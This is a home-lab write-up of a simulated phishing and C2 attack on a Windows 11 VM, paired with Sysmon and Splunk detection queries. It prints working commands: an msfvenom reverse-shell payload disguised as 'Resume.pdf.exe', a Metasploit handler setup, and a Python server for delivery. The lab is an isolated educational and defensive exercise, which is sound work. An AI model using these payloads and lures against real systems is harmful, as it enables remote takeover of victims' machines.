# Malware C2 Detection Lab — Metasploit + Sysmon + Splunk

A home lab simulating a real-world malware delivery and command-and-control (C2) attack, with full detection and logging using Sysmon and Splunk. Built to practice both offensive techniques and blue team detection skills.

---

## Lab Environment

| Machine | OS | IP | Role |
|---|---|---|---|
| kali-attacker | Kali Linux 2025.3 | 192.168.20.11 | Attacker / C2 |
| win11-target | Windows 11 Pro | 192.168.20.10 | Victim |

Both VMs were set up in **Oracle VirtualBox** on an isolated internal network (NAT Network), ensuring no traffic leaves the lab environment.

**Tools used:**
- Kali: Nmap, Metasploit Framework (v6.4.84), msfvenom, Python HTTP server
- Windows: Sysmon (with custom config), Splunk Universal Forwarder → Splunk Enterprise

![VirtualBox Lab Setup](screenshots/19-virtualbox-vms.png)

---

## Attack Overview

This lab simulates a phishing-style payload delivery where a victim is tricked into downloading and executing a malicious file disguised as a resume (`Resume.pdf.exe`). The payload establishes a reverse TCP connection back to the attacker's C2 server.

### MITRE ATT&CK Techniques Covered

| Technique ID | Name | Phase |
|---|---|---|
| T1595 | Active Reconnaissance | Reconnaissance |
| T1204 | User Execution | Execution |
| T1571 | Non-Standard Port | Command & Control |
| T1105 | Ingress Tool Transfer | Command & Control |

---

## Step 1 — Reconnaissance

Used **Nmap** to scan the target machine and identify open ports and running services.

```bash
nmap -A 192.168.20.10 -Pn
```

**Results:**
- Port 135 — MSRPC
- Port 139 — NetBIOS
- Port 445 — SMB
- Port 3389 — RDP (ms-wbt-server)
- Port 8000 — Splunk HTTP
- Port 8089 — Splunk HTTPS

The scan also revealed the target's hostname (`DESKTOP-15Q3OG7`) and confirmed it was a Windows machine — useful for selecting the right payload architecture.

![Nmap Scan Results](screenshots/02-nmap-scan.png)

---

## Step 2 — Payload Creation

Used **msfvenom** to generate a stageless reverse TCP Meterpreter payload disguised as a PDF file.

```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp lhost=192.168.20.11 lport=4444 -f exe -o Resume.pdf.exe
```

- **Payload:** `windows/x64/meterpreter_reverse_tcp` (stageless)
- **Architecture:** x64 (matched to target)
- **Format:** `.exe` with double extension to social engineer the victim
- **Output size:** 210,432 bytes

![Payload Generated](screenshots/05-payload-generated.png)

---

## Step 3 — C2 Handler Setup

Launched **Metasploit** and configured the multi/handler to listen for the incoming reverse connection.

```
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_tcp
set LHOST 192.168.20.11
set LPORT 4444
exploit
```

![Metasploit Handler](screenshots/11-handler-running.png)

---

## Step 4 — Payload Delivery

Hosted the malicious file using Python's built-in HTTP server on the attacker machine:

```bash
python3 -m http.server 9999
```

The victim machine browsed to `http://192.168.20.11:9999` and downloaded `Resume.pdf.exe` — simulating a phishing link click or social engineering scenario.

![HTTP Server](screenshots/12-http-server.png)
![Victim Downloading Payload](screenshots/13-victim-download.png)

---

## Step 5 — Execution & C2 Callback

The victim executed the payload. A reverse TCP connection was established from the victim (`192.168.20.10`) back to the attacker C2 (`192.168.20.11:4444`).

**Confirmed via netstat on victim:**
```
TCP  192.168.20.10:57505  192.168.20.11:4444  ESTABLISHED
```

The `Resume.pdf.exe` process was also visible in Task Manager running in the background.

![Netstat Established Connection](screenshots/14-netstat-established.png)
![Task Manager Process](screenshots/15-taskmanager-process.png)

> **Note:** The Meterpreter session was repeatedly terminated by Windows 11 Pro's kernel-level protections (Memory Integrity / HVCI / Attack Surface Reduction rules) even with Defender disabled — demonstrating the effectiveness of modern endpoint defenses. The C2 callback itself was successfully established and captured in Sysmon logs.

---

## Step 6 — Detection in Splunk

All activity was captured by **Sysmon** and forwarded to **Splunk** via the Universal Forwarder. The following events were identified:

---

### EID 1 — Process Create (T1204: User Execution)

```
index=* EventCode=1 Image="*Resume*"
```

Sysmon captured the exact moment `Resume.pdf.exe` was executed, including the full file path, SHA256 hash, parent process, and MITRE technique mapping.

**Key fields:**
- `RuleName: technique_id=T1204, technique_name=User Execution`
- `Image: C:\Users\demo\Downloads\Resume.pdf.exe`
- `CommandLine: "C:\Users\demo\Downloads\Resume.pdf.exe"`
- `ParentImage: C:\Windows\explorer.exe` — user double-clicked the file
- `IntegrityLevel: Medium`
- `SHA256: 7E0AE7AE057F00DB4B28A27BB4DE4D91A10333041040A647F0B11A07278002C2`

![Splunk EID 1 - Process Create](screenshots/16-splunk-eid1-process-create.png)

---

### EID 3 — Network Connection (T1571: Non-Standard Port)

```
index=* EventCode=3 DestinationIp="192.168.20.11"
```

Sysmon detected the outbound C2 callback from the malicious process to the attacker machine on a non-standard port.

**Key fields:**
- `RuleName: technique_id=T1571, technique_name=Non-Standard Port`
- `Image: C:\Users\demo\Downloads\Resume.pdf.exe`
- `SourceIp: 192.168.20.10`
- `DestinationIp: 192.168.20.11`
- `DestinationPort: 4444`
- `Protocol: tcp`
- `Initiated: true`

![Splunk EID 3 - Network Connection](screenshots/17-splunk-eid3-network.png)

---

### EID 11 — File Created (T1105: Ingress Tool Transfer)

```
index=* EventCode=11 TargetFilename="*Resume*"
```

Sysmon logged the file creation event when the payload was downloaded via Microsoft Edge. Notably, the `Zone.Identifier` alternate data stream was created — a Windows forensic artifact (Mark of the Web) that flags the file as downloaded from the internet.

**Key fields:**
- `Message: File created`
- `Image: C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`
- `TargetFilename: C:\Users\demo\Downloads\Resume.pdf.exe:Zone.Identifier`
- `CreationUtcTime: 2026-04-17 11:37:46`

![Splunk EID 11 - File Created](screenshots/18-splunk-eid11-file-created.png)

---

## Detection Summary

| Sysmon Event | MITRE Technique | What It Shows |
|---|---|---|
| EID 1 - Process Create | T1204 User Execution | Payload executed by user via Explorer |
| EID 3 - Network Connection | T1571 Non-Standard Port | C2 callback to attacker on port 4444 |
| EID 11 - File Created | T1105 Ingress Tool Transfer | Payload downloaded via browser, Mark of the Web |

---

## Key Takeaways

**Offensive:**
- msfvenom makes it trivial to generate convincing payloads
- Double extensions (`.pdf.exe`) can bypass casual user inspection
- Python HTTP server provides instant file hosting for payload delivery

**Defensive:**
- Sysmon with a proper config automatically maps events to MITRE ATT&CK techniques
- Process parent-child relationships (Explorer → Resume.pdf.exe) are a strong detection signal
- Zone.Identifier (Mark of the Web) is a valuable forensic artifact for identifying downloaded files
- Windows 11 Pro's Memory Integrity and ASR rules blocked persistent C2 even with Defender disabled — modern endpoint protection goes beyond traditional AV

---

## Tools & References

- [Metasploit Framework](https://www.metasploit.com/)
- [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [Splunk](https://www.splunk.com/)
- [MITRE ATT&CK](https://attack.mitre.org/)
- [SwiftOnSecurity Sysmon Config](https://github.com/SwiftOnSecurity/sysmon-config)

---

> **Disclaimer:** This lab was conducted in an isolated virtual environment for educational purposes only. All techniques demonstrated are intended for learning defensive security skills.
